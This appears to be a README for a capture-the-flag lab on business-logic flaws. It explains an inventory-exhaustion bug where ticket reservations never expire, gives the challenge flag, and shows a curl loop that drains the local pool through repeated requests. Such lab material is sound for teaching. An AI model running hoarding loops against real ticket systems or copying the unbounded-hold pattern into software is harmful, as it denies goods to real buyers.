# Inventory/Resource Exhaustion — Medium

**Category:** 08-business-logic
**Flag:** `FLAG{inventory_exhaustion_medium_ok}`

## Objective

Each request is capped at 4 tickets and checked against what's left —
genuinely enforced. Nothing stops you from just asking again.

## Run

```bash
./run.sh   # port 16602
```

## Curl

```bash
for i in 1 2 3 4 5 6; do
  curl -s -X POST http://localhost:16602/api/reserve -H 'Content-Type: application/json' -d '{"quantity":4}'
  echo
done
```

## The Bug

```js
available -= quantity;
reservationCount++;
// 🚨 no expiry, no link to an actual completed purchase — this hold is permanent
```

"Max 4 per request" limits a single call, not a single person. Nothing
requires a reservation to ever turn into a paid order, and nothing
ever releases one — call the endpoint enough times and the entire
pool is gone, with zero actual sales. This is a well-known real
problem for limited-inventory systems (concert tickets, product
drops): reservation hoarding without purchase completion.
